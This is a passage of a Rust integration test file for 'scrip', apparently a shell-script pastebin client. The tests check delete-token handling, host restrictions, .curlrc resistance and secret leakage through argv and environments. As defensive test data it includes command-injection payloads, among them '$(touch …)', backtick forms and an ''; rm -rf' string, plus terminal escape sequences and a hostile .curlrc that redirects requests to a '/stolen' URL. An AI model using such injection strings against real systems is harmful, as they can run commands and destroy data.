    let slug = slug_of(&printed_url(&user.run(&["-b", "-t", "2h", &file], b"")));
    assert_eq!(sv.ctx.store.burn_status(&slug).unwrap(), Some(true));

    // Each line keeps the expiry the server answered with.
    let l = lines(&user);
    assert!(near(l[0].2, 600), "{l:?}");
    assert!(near(l[1].2, 30 * 86_400), "{l:?}");
    assert!(near(l[2].2, 7_200), "{l:?}");
}

#[tokio::test(flavor = "multi_thread")]
async fn rm_by_link_or_slug_deletes_the_paste_and_its_line() {
    if skip("rm_by_link_or_slug_deletes_the_paste_and_its_line") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    let urls: Vec<String> = (0..3)
        .map(|i| printed_url(&user.run(&[], format!("paste {i}\n").as_bytes())))
        .collect();
    let ids: Vec<String> = urls.iter().map(|u| slug_of(u)).collect();
    let deleted = |o: Output, slug: &str| {
        assert!(o.status.success(), "{:?}: {}", o.status, text(&o.stderr));
        assert!(o.stdout.is_empty() && o.stderr.is_empty(), "{o:?}");
        assert_eq!(raw(sv.port, slug).0, 404, "{slug} is still there");
    };

    deleted(user.run(&["rm", &local(&urls[0], sv.port)], b""), &ids[0]);
    assert_eq!(slugs(&user), [ids[1].clone(), ids[2].clone()]);
    deleted(user.run(&["rm", &ids[1]], b""), &ids[1]);
    assert_eq!(slugs(&user), [ids[2].clone()]);
    // A link to a line range still names the paste.
    deleted(
        user.run(&["rm", &format!("{}#L1-L2", local(&urls[2], sv.port))], b""),
        &ids[2],
    );
    assert!(slugs(&user).is_empty());
    assert_eq!(entries(&user.folder()), ["tokens"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn rm_of_a_paste_already_gone_drops_its_line() {
    if skip("rm_of_a_paste_already_gone_drops_its_line") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    let slug = slug_of(&printed_url(&user.run(&[], b"soon gone\n")));
    assert!(sv.ctx.store.delete_paste(&slug).unwrap());

    let o = user.run(&["rm", &slug], b"");
    assert!(o.status.success(), "{:?}: {}", o.status, text(&o.stderr));
    assert!(o.stdout.is_empty());
    assert!(
        text(&o.stderr).contains("was already gone"),
        "{}",
        text(&o.stderr)
    );
    assert!(slugs(&user).is_empty());

    // With the line gone, there is nothing left to send.
    let o = user.run(&["rm", &slug], b"");
    assert_eq!(o.status.code(), Some(1));
    assert!(
        text(&o.stderr).contains("no delete token for"),
        "{}",
        text(&o.stderr)
    );
}

/// Anyone can put a slug of yours behind a host of theirs, so `scrip rm`
/// sends a token to the server in use and nowhere else. A link to another
/// server, or to another spelling of the same one, stops it before the
/// token file is read.
#[test]
fn rm_sends_the_token_only_to_the_server_in_use() {
    if skip("rm_sends_the_token_only_to_the_server_in_use") {
        return;
    }
    let ours = FakeServer::new(200, b"deleted\n".to_vec());
    let theirs = FakeServer::new(200, b"deleted\n".to_vec());
    let (o, t) = (ours.url(), theirs.url());
    let mut user = User::new(ours.port);
    let seed = format!("keep1 {TOKEN} {far}\nabcd1234 {TOKEN} {far}\n", far = far());
    let seeded = user.seed(&seed);
    let key = format!("AGE-SECRET-KEY-1{}", "Q".repeat(58));
    let localhost = o.replace("127.0.0.1", "localhost");
    let https = o.replace("http://", "https://");
    for (link, there) in [
        (format!("{t}/abcd1234"), t.clone()),
        (format!("{t}/raw/abcd1234"), t.clone()),
        (format!("{t}/abcd1234/?lang=rust#{key}"), t.clone()),
        ("https://t.local/abcd1234".into(), "https://t.local".into()),
        (format!("{localhost}/abcd1234"), localhost.clone()),
        (format!("{https}/abcd1234"), https.clone()),
        (format!("{o}/p/abcd1234"), format!("{o}/p")),
    ] {
        let err = one_error(&user.run(&["rm", &link], b""));
        assert_eq!(
            err,
            format!(
                "scrip: the delete token goes only to {o}, and this link is on {there}. \
                 If you made the paste there, set SCRIP_URL={there}"
            ),
            "{link}"
        );
        assert_eq!(ours.hits() + theirs.hits(), 0, "{link}");
        assert_eq!(std::fs::read(user.tokens()).unwrap(), seeded, "{link}");
        assert_eq!(entries(&user.folder()), ["tokens"], "{link}");
    }

    // A link on the server in use, in any of its forms, and a bare slug send
    // the token there.
    for arg in [
        format!("{o}/abcd1234"),
        format!("{o}/raw/abcd1234/"),
        format!("{o}/abcd1234?lang=rust#{key}"),
        "abcd1234".into(),
    ] {
        user.seed(&seed);
        let out = user.run(&["rm", &arg], b"");
        assert!(
            out.status.success() && out.stdout.is_empty() && out.stderr.is_empty(),
            "{arg}: {out:?}"
        );
        assert_eq!(slugs(&user), ["keep1"], "{arg}");
        let sent = text(&ours.requests().pop().unwrap());
        assert!(sent.starts_with("DELETE /abcd1234 HTTP/1.1\r\n"), "{sent}");
        assert!(
            sent.contains(&format!("\r\nX-Delete-Token: {TOKEN}\r\n")),
            "{sent}"
        );
    }
    assert_eq!(ours.hits(), 4);

    // A path in SCRIP_URL is part of the server too.
    user.url = Some(format!("{o}/p"));
    user.seed(&seed);
    let err = one_error(&user.run(&["rm", &format!("{o}/abcd1234")], b""));
    let refusal = format!("goes only to {o}/p, and this link is on {o}.");
    assert!(err.contains(&refusal), "{err}");
    assert_eq!(ours.hits(), 4);
    let out = user.run(&["rm", &format!("{o}/p/abcd1234")], b"");
    assert!(out.status.success(), "{out:?}");
    let sent = text(&ours.requests().pop().unwrap());
    assert!(
        sent.starts_with("DELETE /p/abcd1234 HTTP/1.1\r\n"),
        "{sent}"
    );
    assert_eq!(theirs.hits(), 0);
}

/// SCRIP_URL may end in a slash. Pastes and their links come out as without
/// it, and scrip rm takes the same links.
#[tokio::test(flavor = "multi_thread")]
async fn scrip_url_may_end_in_a_slash() {
    if skip("scrip_url_may_end_in_a_slash") {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    let without = printed_url(&user.run(&[], b"without\n"));
    user.url = Some(format!("http://127.0.0.1:{}/", sv.port));
    let with: Vec<String> = (0..3)
        .map(|i| printed_url(&user.run(&[], format!("with {i}\n").as_bytes())))
        .collect();
    for url in with.iter().chain([&without]) {
        assert_eq!(url, &format!("https://t.local/{}", slug_of(url)));
        assert_eq!(raw(sv.port, &slug_of(url)).0, 200, "{url}");
    }
    for (arg, url) in [
        (local(&without, sv.port), &without),
        (local(&with[0], sv.port) + "/", &with[0]),
        (slug_of(&with[1]), &with[1]),
        (
            format!("http://127.0.0.1:{}/raw/{}", sv.port, slug_of(&with[2])),
            &with[2],
        ),
    ] {
        let o = user.run(&["rm", &arg], b"");
        assert!(
            o.status.success() && o.stdout.is_empty() && o.stderr.is_empty(),
            "{arg}: {o:?}"
        );
        assert_eq!(raw(sv.port, &slug_of(url)).0, 404, "{arg}");
    }
    assert!(slugs(&user).is_empty());
}

#[tokio::test(flavor = "multi_thread")]
async fn an_error_reply_leaves_the_token_file_alone() {
    if skip("an_error_reply_leaves_the_token_file_alone") {
        return;
    }
    let sv = serve(|c| c.max_paste_bytes = 16).await;
    let mut user = User::new(sv.port);
    // The expired line stays too: a run that fails does not rewrite the file.
    let seeded = user.seed(&format!("live1 {TOKEN} {}\nold1 {TOKEN} 1\n", far()));
    let untouched = |user: &User| {
        assert_eq!(std::fs::read(user.tokens()).unwrap(), seeded);
        assert_eq!(entries(&user.folder()), ["tokens"]);
    };

    let o = user.run(&[&user.file("big", &[b'x'; 100])], b"");
    assert_eq!(o.status.code(), Some(1));
    assert!(o.stdout.is_empty());
    let err = text(&o.stderr);
    assert!(
        err.contains("413") && err.contains("paste too large"),
        "{err:?}"
    );
    untouched(&user);

    // Only the printable ASCII of the first line of an error page reaches
    // the terminal.
    let fake = FakeServer::new(
        500,
        b"\x1b]0;owned\x07\x1b[2J\xc2\x9b31m\x9bboom\r\nsecond line\n".to_vec(),
    );
    user.url = Some(fake.url());
    let o = user.run(&[&user.file("small", b"hi\n")], b"");
    assert_eq!(o.status.code(), Some(1));
    assert!(o.stdout.is_empty());
    assert_eq!(
        text(&o.stderr),
        "scrip: the server answered 500: ]0;owned[2J31mboom\n"
    );
    untouched(&user);

    // A delete that fails keeps the line.
    let o = user.run(&["rm", "live1"], b"");
    assert_eq!(o.status.code(), Some(1));
    assert!(
        text(&o.stderr).contains("answered 500"),
        "{}",
        text(&o.stderr)
    );
    assert_eq!(fake.hits(), 2);
    untouched(&user);
}

#[tokio::test(flavor = "multi_thread")]
async fn an_expired_line_is_dropped_on_the_next_run() {
    if skip("an_expired_line_is_dropped_on_the_next_run") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    // The last line has no newline, as after an edit by hand, and stays.
    user.seed(&format!(
        "old1 {TOKEN} 1\nnot a line\nkeep1 {TOKEN} {}",
        far()
    ));
    let slug = slug_of(&printed_url(&user.run(&[], b"new\n")));
    assert_eq!(slugs(&user), ["keep1".to_string(), slug]);
}

/// A line of the token file in any shape other than the one this script
/// writes is used for nothing and dropped by the next rewrite. It runs
/// nothing, and none of its bytes reaches stdout, stderr or a request.
#[test]
fn a_hostile_token_file_runs_nothing_and_loses_its_bad_lines() {
    const KEEP1: &str = "1111aaaa1111aaaa1111aaaa1111aaaa";
    const KEEP2: &str = "2222bbbb2222bbbb2222bbbb2222bbbb";
    const BAD: &str = "3333cccc3333cccc3333cccc3333cccc";
    if skip("a_hostile_token_file_runs_nothing_and_loses_its_bad_lines") {
        return;
    }
    let far = far();
    let fake = FakeServer::new(
        200,
        reply(&[
            "https://t.local/abcd1234".into(),
            "https://t.local/raw/abcd1234".into(),
            TOKEN.into(),
            far.to_string(),
        ]),
    );
    let user = User::new(fake.port);
    let marker = user.dir.path().join("ran");
    let m = marker.display();
    let bad = [
        format!("$(touch {m}) {BAD} {far}"),
        format!("keep3 $(touch${{IFS}}{m}) {far}"),
        format!("`touch {m}` {BAD} {far}"),
        format!("keep3 {BAD} `touch${{IFS}}{m}`"),
        format!("keep3;touch {m} {BAD} {far}"),
        format!("keep3 {BAD} {far};touch${{IFS}}{m}"),
        format!("keep3 {BAD} {far} {}", "x".repeat(100_000)),
        format!("{} {BAD} {far}", "y".repeat(100_000)),
        format!("keep3 {BAD} {far} too many"),
        format!("ke/ep3 {BAD} {far}"),
        format!("keep3 {} {far}", "g".repeat(32)),
        format!("keep3 {} {far}", BAD.to_uppercase()),
        // Read without -r, the backslash would join keep2's line to this one.
        format!("keep3 {BAD} {far}\\"),
    ];
    let hostile = format!(
        "keep1 {KEEP1} {far}\n{}\nkeep2 {KEEP2} {far}\n",
        bad.join("\n")
    );
    // Bytes that only the bad lines have.
    let upper = BAD.to_uppercase();
    let traces = [
        "touch",
        "xxxxxxxxxx",
        "yyyyyyyyyy",
        "too many",
        "ke/ep3",
        "gggggggggg",
        BAD,
        &upper,
    ];
    let clean = |what: &str, bytes: &[u8]| {
        for t in traces {
            assert!(!holds(bytes, t.as_bytes()), "{t:?} in {what}");
        }
    };

    let seeded = user.seed(&hostile);
    let o = user.run(&[], b"a paste\n");
    assert_eq!(printed_url(&o), "https://t.local/abcd1234");
    clean(
        "the output of a paste",
        &[&o.stdout[..], &o.stderr].concat(),
    );
    assert_eq!(
        std::fs::read_to_string(user.tokens()).unwrap(),
        format!("keep1 {KEEP1} {far}\nkeep2 {KEEP2} {far}\nabcd1234 {TOKEN} {far}\n")
    );

    user.seed(&hostile);
    let o = user.run(&["rm", "keep1"], b"");
    assert!(
        o.status.success() && o.stdout.is_empty() && o.stderr.is_empty(),
        "{o:?}"
    );
    assert_eq!(
        std::fs::read_to_string(user.tokens()).unwrap(),
        format!("keep2 {KEEP2} {far}\n")
    );
    let sent = fake.requests().pop().unwrap();
    assert!(
        sent.starts_with(b"DELETE /keep1 HTTP/1.1\r\n"),
        "{}",
        text(&sent)
    );
    assert!(holds(
        &sent,
        format!("\r\nX-Delete-Token: {KEEP1}\r\n").as_bytes()
    ));

    // Only bad lines name keep3, so it has no token, and the failed run
    // leaves the file as it was.
    user.seed(&hostile);
    let o = user.run(&["rm", "keep3"], b"");
    clean("the output of rm", &o.stderr);
    assert_eq!(
        one_error(&o),
        format!(
            "scrip: no delete token for keep3 in {}",
            user.tokens().display()
        )
    );
    assert_eq!(std::fs::read(user.tokens()).unwrap(), seeded);

    assert!(!marker.exists(), "a line of the token file ran");
    assert_eq!(fake.hits(), 2);
    for req in fake.requests() {
        clean("a request", &req);
        assert!(!holds(&req, b"keep3") && !holds(&req, KEEP2.as_bytes()));
    }
    assert_eq!(entries(&user.folder()), ["tokens"]);
}

#[test]
fn a_fake_reply_cannot_run_anything() {
    if skip("a_fake_reply_cannot_run_anything") {
        return;
    }
    let mut user = User::new(0);
    let root = user.dir.path().to_path_buf();
    let victim = root.join("victim");
    std::fs::create_dir(&victim).unwrap();
    std::fs::write(victim.join("keep"), b"").unwrap();
    let file = user.file("f", b"hello\n");
    let seeded = user.seed(&format!("keep1 {TOKEN} {}\n", far()));
    let good = [
        "https://t.local/abcd1234".to_string(),
        "https://t.local/raw/abcd1234".to_string(),
        TOKEN.to_string(),
        far().to_string(),
    ];

    for (f, field) in ["url", "raw_url", "delete_token", "expires_at"]
        .into_iter()
        .enumerate()
    {
        for i in 0..5 {
            let marker = root.join(format!("ran-{field}-{i}"));
            let m = marker.display();
            let payload = match i {
                0 => format!("$(touch {m})"),
                1 => format!("`touch {m}`"),
                2 => format!("'; rm -rf {}; touch {m}; '", victim.display()),
                3 => format!("\ntouch {m}\n"),
                _ => format!("\\\"; touch {m}; \\\""),
            };
            let mut values = good.clone();
            values[f].push_str(&payload);
            let fake = FakeServer::new(200, reply(&values));
            user.url = Some(fake.url());
            let o = user.run(&[&file], b"");
            let case = format!("{field} + {payload:?}");
            assert_eq!(o.status.code(), Some(1), "{case}: {}", text(&o.stderr));
            assert!(o.stdout.is_empty(), "{case}: {}", text(&o.stdout));
            assert!(
                text(&o.stderr).contains("not the one scrip expects"),
                "{case}: {}",
                text(&o.stderr)
            );
            assert_eq!(fake.hits(), 1, "{case}: the reply never reached the script");
            assert!(!marker.exists(), "{case} ran");
            assert!(victim.join("keep").exists(), "{case} deleted the victim");
            assert_eq!(std::fs::read(user.tokens()).unwrap(), seeded, "{case}");
            assert_eq!(entries(&user.folder()), ["tokens"], "{case}");
            assert_eq!(entries(&user.work()), ["f"], "{case}");
        }
    }

    // The same fake server with clean values is believed, so the refusals
    // above came from the values.
    let fake = FakeServer::new(200, reply(&good));
    user.url = Some(fake.url());
    assert_eq!(printed_url(&user.run(&[&file], b"")), good[0]);
    assert_eq!(slugs(&user), ["keep1", "abcd1234"]);
}

/// curl reads ~/.curlrc unless -q comes first, and a .curlrc can add a
/// request, a header or a proxy, or send the reply to a file. Every curl of
/// the script starts with -q, so a paste, rm and get send the same requests
/// with one.
#[test]
fn a_curlrc_changes_no_request() {
    if skip("a_curlrc_changes_no_request") {
        return;
    }
    let answer = reply(&[
        "https://t.local/abcd1234".into(),
        "https://t.local/raw/abcd1234".into(),
        TOKEN.into(),
        far().to_string(),
    ]);
    let ours = FakeServer::new(200, answer.clone());
    let elsewhere = FakeServer::new(200, answer.clone());
    let user = User::new(ours.port);
    let written = user.dir.path().join("written");
    std::fs::write(
        user.home().join(".curlrc"),
        format!(
            "url = \"{e}/stolen\"\nheader = \"X-From-Curlrc: 1\"\n\
             output = \"{w}\"\nproxy = \"{e}\"\n",
            e = elsewhere.url(),
            w = written.display()
        ),
    )
    .unwrap();

    let link = format!("{}/abcd1234", ours.url());
    assert_eq!(
        printed_url(&user.run(&[], b"a paste\n")),
        "https://t.local/abcd1234"
    );
    let o = user.run(&["get", &link], b"");
    assert!(o.status.success() && o.stderr.is_empty(), "{o:?}");
    assert_eq!(o.stdout, answer);
    let o = user.run(&["rm", &link], b"");
    assert!(
        o.status.success() && o.stdout.is_empty() && o.stderr.is_empty(),
        "{o:?}"
    );
    assert!(slugs(&user).is_empty());

    assert_eq!(elsewhere.hits(), 0, "a request went where the .curlrc says");
    assert!(!written.exists(), "curl wrote where the .curlrc says");
    let sent: Vec<String> = ours.requests().iter().map(|r| text(r)).collect();
    assert_eq!(sent.len(), 3, "{sent:?}");
    assert!(sent[0].starts_with("POST / HTTP/1.1\r\n"), "{}", sent[0]);
    assert!(sent[0].ends_with("\r\n\r\na paste\n"), "{}", sent[0]);
    assert!(
        sent[1].starts_with("GET /raw/abcd1234 HTTP/1.1\r\n"),
        "{}",
        sent[1]
    );
    assert!(
        sent[2].starts_with("DELETE /abcd1234 HTTP/1.1\r\n"),
        "{}",
        sent[2]
    );
    for s in &sent {
        assert!(!s.contains("X-From-Curlrc") && !s.contains("stolen"), "{s}");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn no_command_line_carries_a_token() {
    if skip("no_command_line_carries_a_token") {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    // Every program the script runs goes through a shim that logs its
    // arguments: what `ps` would show.
    let log = user.dir.path().join("argv.log");
    let shims = user.dir.path().join("shims");
    std::fs::create_dir(&shims).unwrap();
    for tool in TOOLS {
        let Some(real) = which(tool, &user.path) else {
            continue;
        };
        let shim = shims.join(tool);
        std::fs::write(
            &shim,
            format!(
                "#!/bin/sh\nprintf '%s\\n' \"{tool} $*\" >>'{}'\nexec '{}' \"$@\"\n",
                log.display(),
                real.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&shim, Permissions::from_mode(0o755)).unwrap();
    }
    let mut path = OsString::from(&shims);
    path.push(":");
    path.push(&user.path);
    user.path = path;

    let first = printed_url(&user.run(&[], b"one\n"));
    let second = printed_url(&user.run(&["-b", "-t", "1h"], b"two\n"));
    let l = lines(&user);
    let argv = std::fs::read_to_string(&log).unwrap();
    assert_eq!(
        argv.lines().filter(|a| a.starts_with("curl ")).count(),
        2,
        "{argv}"
    );
    // A link from the server is as private as the token until it is shared.
    for secret in [&l[0].1, &l[1].1, &slug_of(&first), &slug_of(&second)] {
        assert!(
            !argv.contains(secret.as_str()),
            "{secret} on a command line:\n{argv}"
        );
    }

    assert!(user
        .run(&["rm", &local(&first, sv.port)], b"")
        .status
        .success());
    assert!(sv.ctx.store.delete_paste(&slug_of(&second)).unwrap());
    assert!(user
        .run(&["rm", &local(&second, sv.port)], b"")
        .status
        .success());
    let argv = std::fs::read_to_string(&log).unwrap();
    assert_eq!(
        argv.lines().filter(|a| a.starts_with("curl ")).count(),
        4,
        "{argv}"
    );
    for token in [&l[0].1, &l[1].1] {
        assert!(
            !argv.contains(token.as_str()),
            "{token} on a command line:\n{argv}"
        );
    }

    // The same for keys, over -e and over get with the link on standard
    // input, one that works and one that keeps a burn paste.
    if skip_age("no_command_line_carries_a_token, over -e and get") {
        return;
    }
    let (url, key) = printed_link(&user.run(&["-e"], b"three\n"));
    let (burn, _) = printed_link(&user.run(&["-e", "-b"], b"four\n"));
    let link = format!("{}#{key}\n", local(&url, sv.port));
    let o = user.run(&["get"], link.as_bytes());
    assert_eq!(o.stdout, b"three\n", "{o:?}");
    let link = format!("{}#{key}\n", local(&burn, sv.port));
    assert_eq!(user.run(&["get"], link.as_bytes()).status.code(), Some(1));
    assert!(user.folder().join("kept").exists());
    let argv = std::fs::read_to_string(&log).unwrap();
    for program in ["age ", "age-keygen ", "grep ", "uname "] {
        assert!(
            argv.lines().any(|a| a.starts_with(program)),
            "no {program}in the log:\n{argv}"
        );
    }
    for secret in ["AGE-SECRET-KEY-", &key, &slug_of(&url), &slug_of(&burn)] {
        assert!(
            !argv.contains(secret),
            "{secret} on a command line:\n{argv}"
        );
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn no_program_gets_the_key_in_its_environment() {
    if skip_age("no_program_gets_the_key_in_its_environment") {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    // Every program the script runs goes through a shim that logs its name
    // and whether its environment holds a key, yes or no. The environment
    // itself goes nowhere.
    let log = user.dir.path().join("env.log");
    let shims = user.dir.path().join("shims");
    std::fs::create_dir(&shims).unwrap();
    for tool in TOOLS {
        let Some(real) = which(tool, &user.path) else {
            continue;
        };
        let shim = shims.join(tool);
        std::fs::write(
            &shim,
            format!(
                "#!/bin/sh\n\
                 case \"$(export -p)\" in\n\
                 *[Aa][Gg][Ee]-[Ss][Ee][Cc][Rr][Ee][Tt]-[Kk][Ee][Yy]-*) held=yes ;;\n\
                 *) held=no ;;\n\
                 esac\n\
                 printf '%s %s\\n' {tool} \"$held\" >>'{}'\n\
                 exec '{}' \"$@\"\n",
                log.display(),
                real.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&shim, Permissions::from_mode(0o755)).unwrap();
    }
    let mut path = OsString::from(&shims);
    path.push(":");
    path.push(&user.path);
    user.path = path;
    // The user's environment holds the names the script gives the key and
    // the link.
    let run = |args: &[&str], input: &[u8]| {
        let mut cmd = user.command(Path::new(SCRIPT_PATH), args);
        for name in ["key", "made", "frag", "line", "bare"] {
            cmd.env(name, "dummy");
        }
        let mut child = cmd.spawn().unwrap();
        let _ = child.stdin.take().unwrap().write_all(input);
        finish(child)
    };
    // The programs of one run include `want`, and none of them got a key.
    // The log then starts afresh.
    let check = |what: &str, want: &[&str]| {
        let started = std::fs::read_to_string(&log).unwrap();
        std::fs::remove_file(&log).unwrap();
        for tool in want {
            assert!(
                started.lines().any(|l| l.split(' ').next() == Some(*tool)),
                "{what}: no {tool} in the log:\n{started}"
            );
        }
        for line in started.lines() {
            let (tool, held) = line.split_once(' ').unwrap();
            assert_eq!(held, "no", "{what}: {tool} got a key in its environment");
        }
    };

    let (url, key) = printed_link(&run(&["-e"], b"between two people\n"));
    check("-e", &["age-keygen", "age", "curl"]);
    let link = format!("{}#{key}", local(&url, sv.port));
    let o = run(&["get", &link], b"");
    assert!(o.status.success() && o.stderr.is_empty(), "{o:?}");
    assert_eq!(o.stdout, b"between two people\n");
    check("get with the link as argument", &["curl", "age"]);
    let o = run(&["get"], format!("{link}\n").as_bytes());
    assert!(o.status.success() && o.stderr.is_empty(), "{o:?}");
    assert_eq!(o.stdout, b"between two people\n");
    check("get with the link on standard input", &["curl", "age"]);
}

#[test]
fn no_program_gets_a_token_or_a_link_in_its_environment() {
    // A slug and two delete tokens that nothing else in the environment or
    // the paths of a run holds.
    const SLUG: &str = "u7tq2ex9ot4ue6wz";
    const PASTE_TOKEN: &str = "e7d3c9b1a5f2e8d4c6b0a9f3e1d7c5b2";
    const OTHER_TOKEN: &str = "5e0d8c2b7a1f9e3d6c4b8a2f0e5d9c1b";
    if skip("no_program_gets_a_token_or_a_link_in_its_environment") {
        return;
    }
    let mut user = User::new(0);
    // The line of another paste, which every save carries over.
    user.seed(&format!("keep1 {OTHER_TOKEN} {}\n", far()));
    // One answer for the upload, the DELETE of rm and the GET of get.
    let body = reply(&[
        format!("https://t.local/{SLUG}"),
        format!("https://t.local/raw/{SLUG}"),
        PASTE_TOKEN.to_string(),
        far().to_string(),
    ]);
    let fake = FakeServer::new(200, body.clone());
    user.url = Some(fake.url());
    // Every program the script runs goes through a shim that logs its name
    // and whether its environment holds either token or the slug, yes or
    // no. The environment itself goes nowhere.
    let log = user.dir.path().join("env.log");
    let shims = user.dir.path().join("shims");
    std::fs::create_dir(&shims).unwrap();
    for tool in TOOLS {
        let Some(real) = which(tool, &user.path) else {
            continue;
        };
        let shim = shims.join(tool);
        std::fs::write(
            &shim,
            format!(
                "#!/bin/sh\n\
                 case \"$(export -p)\" in\n\
                 *{PASTE_TOKEN}* | *{OTHER_TOKEN}* | *{SLUG}*) held=yes ;;\n\
                 *) held=no ;;\n\
                 esac\n\
                 printf '%s %s\\n' {tool} \"$held\" >>'{}'\n\
                 exec '{}' \"$@\"\n",
                log.display(),
                real.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&shim, Permissions::from_mode(0o755)).unwrap();
    }
    let mut path = OsString::from(&shims);
    path.push(":");
    path.push(&user.path);
    user.path = path;
    // The user's environment holds every name the script unsets.
    let run = |args: &[&str], input: &[u8]| {
        let mut cmd = user.command(Path::new(SCRIPT_PATH), args);
        for name in [
            "key", "made", "frag", "line", "bare", "at", "token", "unsaved", "kept", "url", "slug",
            "out", "reply", "fields", "to", "s", "t", "e", "rest",
        ] {
            cmd.env(name, "dummy");
        }
        let mut child = cmd.spawn().unwrap();
        let _ = child.stdin.take().unwrap().write_all(input);
        finish(child)
    };
    // A tool that sh runs itself, as mksh runs cat, starts no program, so no
    // shim sees it.
    let builtin = |tool: &str| {
        let o = Command::new("sh")
            .args(["-c", "command -v \"$1\"", "sh", tool])
            .output()
            .unwrap();
        text(&o.stdout) == format!("{tool}\n")
    };
    // The programs of one run include `want`, less the builtins of sh. Names
    // the ones that got a token or the slug, if any, and starts the log
    // afresh.
    let check = |what: &str, want: &[&str]| {
        let started = std::fs::read_to_string(&log).unwrap();
        std::fs::remove_file(&log).unwrap();
        for tool in want {
            assert!(
                started.lines().any(|l| l.split(' ').next() == Some(*tool)) || builtin(tool),
                "{what}: no {tool} in the log:\n{started}"
            );
        }
        let got: Vec<&str> = started.lines().filter(|l| !l.ends_with(" no")).collect();
        (!got.is_empty()).then(|| format!("{what}: {}", got.join(", ")))
    };
    let mut leaks = Vec::new();

    let url = printed_url(&run(&[], b"a paste\n"));
    assert_eq!(url, format!("https://t.local/{SLUG}"));
    leaks.extend(check(
        "a paste from standard input",
        &["curl", "sed", "cat", "date", "mkdir", "mv", "rmdir"],
    ));
    let link = format!("{}/{SLUG}", fake.url());
    let o = run(&["rm", &link], b"");
    assert!(o.status.success() && o.stderr.is_empty(), "{o:?}");
    assert_eq!(slugs(&user), ["keep1"]);
    leaks.extend(check(
        "rm",
        &["curl", "date", "mkdir", "cat", "mv", "rmdir"],
    ));
    let o = run(&["get", &link], b"");
    assert!(o.status.success() && o.stderr.is_empty(), "{o:?}");
    assert_eq!(o.stdout, body);
    leaks.extend(check(
        "get with the link as argument",
        &["curl", "head", "grep", "cat"],
    ));
    let o = run(&["get"], format!("{link}\n").as_bytes());
    assert!(o.status.success() && o.stderr.is_empty(), "{o:?}");
    assert_eq!(o.stdout, body);
    leaks.extend(check(
        "get with the link on standard input",
        &["curl", "head", "grep", "cat"],
    ));

    if !skip_age("no_program_gets_a_token_or_a_link_in_its_environment, over -e and keep") {
        let (url, _) = printed_link(&run(&["-e"], b"between two people\n"));
        assert_eq!(url, format!("https://t.local/{SLUG}"));
        leaks.extend(check("-e", &["age-keygen", "age", "curl"]));
        // The armour that -e sent comes back as a burn paste under the same
        // slug, for a link with a valid key that does not fit. age fails,
        // and scrip keeps the armour.
        let sent = fake.requests().pop().unwrap();
        let start = sent.windows(4).position(|w| w == b"\r\n\r\n").unwrap() + 4;
        let armour = sent[start..].to_vec();
        assert!(armour.starts_with(ARMOUR), "{}", text(&armour));
        let burn = FakeServer::with_headers(200, "X-Scrip-Burn: 1\r\n", armour.clone());
        let link = format!("{}/{SLUG}#{}", burn.url(), new_key());
        let o = run(&["get", &link], b"");
        assert_eq!(o.status.code(), Some(1), "{o:?}");
        let kept = user.folder().join(format!("kept/{SLUG}.age"));
        assert_eq!(std::fs::read(&kept).unwrap(), armour);
        leaks.extend(check(
            "get of a burn paste that scrip keeps",
            &["curl", "age", "mkdir", "cat"],
        ));
    }
    assert!(
        leaks.is_empty(),
        "a token or the slug reached the environment of\n{}",
        leaks.join("\n")
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn pastes_that_end_at_once_keep_every_line() {
    if skip("pastes_that_end_at_once_keep_every_line") {
        return;
    }
    let sv = server().await;
    let user = User::new(sv.port);
    let runs: Vec<Child> = (0..8)
        .map(|i| {
            user.spawn(
                Path::new(SCRIPT_PATH),
                &[],
                format!("paste {i}\n").as_bytes(),
            )
        })
        .collect();
    let mut want: Vec<String> = runs
        .into_iter()
        .map(|run| slug_of(&printed_url(&finish(run))))
        .collect();
    let mut got = slugs(&user);
    want.sort();
    got.sort();
    assert_eq!(got, want);
    assert_eq!(entries(&user.folder()), ["tokens"]);
}

/// A run that receives a trapped signal while its release `rmdir` is running
/// has saved its token and its lock is gone. Cleanup must not remove the lock
/// a second run has taken, and must not report the saved token as lost.
#[tokio::test(flavor = "multi_thread")]
async fn a_signal_while_releasing_the_lock_does_not_delete_the_next_lock() {
    if skip("a_signal_while_releasing_the_lock_does_not_delete_the_next_lock") {
        return;
    }
    let sv = server().await;
    let mut user = User::new(sv.port);
    let real = which("rmdir", &user.path).expect("rmdir on the PATH");
    let shims = user.dir.path().join("shims");
    std::fs::create_dir(&shims).unwrap();
    let flags = user.dir.path().join("flags");
    std::fs::create_dir(&flags).unwrap();
    let shim = shims.join("rmdir");
    std::fs::write(
        &shim,
        format!(
            r#"#!/bin/sh
real='{}'
flags='{}'
case "$1" in */lock) ;; *) exec "$real" "$@" ;; esac
if [ ! -e "$flags/started" ]; then
  : > "$flags/started"
  printf '%s\n' "$PPID" > "$flags/parent"
  "$real" "$@" || exit $?
  : > "$flags/removed"
  i=0
  while [ ! -d "$1" ] && [ "$i" -lt 200 ]; do
    sleep 0.05
    i=$((i + 1))
  done
  if [ -d "$1" ]; then : > "$flags/next"; fi
  kill -TERM "$PPID" 2>/dev/null
  exit 0
fi
if [ "$PPID" = "$(cat "$flags/parent" 2>/dev/null)" ]; then
  exec "$real" "$@"
fi
i=0
while [ ! -e "$flags/last" ] && [ "$i" -lt 200 ]; do
  sleep 0.05
  i=$((i + 1))
done
exec "$real" "$@"
"#,
            real.display(),
            flags.display()
        ),
    )
    .unwrap();
    std::fs::set_permissions(&shim, Permissions::from_mode(0o755)).unwrap();
    let mut path = OsString::from(&shims);
    path.push(":");
    path.push(&user.path);
    user.path = path;

    let first = user.spawn(Path::new(SCRIPT_PATH), &[], b"first\n");
    let removed = flags.join("removed");
    let deadline = Instant::now() + Duration::from_secs(10);
    while !removed.exists() {
        assert!(
            Instant::now() < deadline,
            "run A did not reach the lock release"
        );
        std::thread::sleep(Duration::from_millis(5));
    }
    let second = user.spawn(Path::new(SCRIPT_PATH), &[], b"second\n");
